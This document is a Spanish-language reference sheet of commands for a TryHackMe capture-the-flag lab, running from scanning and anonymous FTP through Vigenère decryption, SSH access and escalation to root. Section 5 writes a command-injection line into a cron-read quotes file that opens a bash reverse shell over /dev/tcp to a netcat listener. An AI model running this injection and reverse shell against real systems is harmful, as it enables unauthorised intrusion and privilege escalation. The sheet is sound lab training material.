# Comandos de referencia — LAB-020

Usa estos comandos solo dentro de la máquina de TryHackMe que te hayan asignado. Sustituye IP_TUN0 por la dirección real que muestre ip -br addr show tun0. Las credenciales y las banderas se omiten de este archivo.

## 1. Confirmar VPN y escanear el objetivo

~~~bash
ip -br addr show tun0
nmap --top-ports 100 -sV -sC -oN nmap-top100.txt 10.64.176.37
~~~

La dirección correcta fue 10.64.176.37. La prueba contra 10.63.176.37 era un error de transcripción y no encontró el host.

## 2. Descargar el archivo de FTP anónimo

~~~bash
wget -O dad_tasks ftp://anonymous:anonymous@10.64.176.37/dad_tasks
base64 -d dad_tasks > dad_tasks_decoded.txt
~~~

El resultado Base64 seguía cifrado. La clave Vigenère indicada por la pista era namelesstwo. El siguiente código reproduce el descifrado sin incluir la contraseña resultante en el informe:

~~~python
cipher = open("dad_tasks_decoded.txt", encoding="utf-8").read()
key = "namelesstwo"
plain = []
key_pos = 0

for ch in cipher:
    if ch.isalpha():
        base = ord("A") if ch.isupper() else ord("a")
        cipher_value = ord(ch) - base
        key_value = ord(key[key_pos % len(key)]) - ord("a")
        plain.append(chr((cipher_value - key_value) % 26 + base))
        key_pos += 1
    else:
        plain.append(ch)

result = "".join(plain)
open("dad_tasks_plain.txt", "w", encoding="utf-8").write(result)
print(result)
~~~

## 3. Acceso SSH y revisión de permisos

~~~bash
ssh weston@10.64.176.37
id
sudo -l
cat /usr/bin/bees
cat /opt/.dads_scripts/spread_the_quotes.py
ls -l /opt/.dads_scripts/.files/.quotes
~~~

Introduce la contraseña recuperada cuando SSH la solicite; no la escribas en este documento ni en un comando guardado.

## 4. Preparar el listener en Parrot

En otra terminal de Parrot:

~~~bash
ip -br addr show tun0
nc -lvnp 4444
~~~

En esta práctica UFW bloqueaba la entrada. Si la regla sigue siendo necesaria, se permitió únicamente el puerto 4444 por tun0 desde el objetivo:

~~~bash
sudo ufw allow in on tun0 from 10.64.176.37 to any port 4444 proto tcp
~~~

## 5. Observar la ejecución como Cage

Antes de escribir, guarda una copia local de .quotes. Desde la sesión SSH de Weston, el patrón usado fue:

~~~bash
cp /opt/.dads_scripts/.files/.quotes ~/quotes.original
printf '%s\n' "; /bin/bash -c 'bash -i >& /dev/tcp/IP_TUN0/4444 0>&1'" > /opt/.dads_scripts/.files/.quotes
~~~

Reemplaza IP_TUN0 por la IP de tun0 de Parrot. El comando escribe una línea en .quotes; la ejecución ocurre cuando el proceso periódico de citas vuelve a ejecutarse. La llamada insegura a os.system interpreta el separador de órdenes. No cierres el listener mientras esperas la conexión.

## 6. Mejorar la shell y verificar las cuentas

En la conexión recibida:

~~~bash
whoami
python3 -c 'import pty; pty.spawn("/bin/bash")'
id
~~~

Los correos de Cage indicaron la clave Vigenère FACE. Descifra la pista localmente, evita guardar la contraseña en historial o en el repositorio y úsala cuando su - la solicite.

~~~bash
su -
id
whoami
~~~

La verificación final debe mostrar uid 0(root). Los valores de las banderas se guardan solo en las evidencias privadas locales.
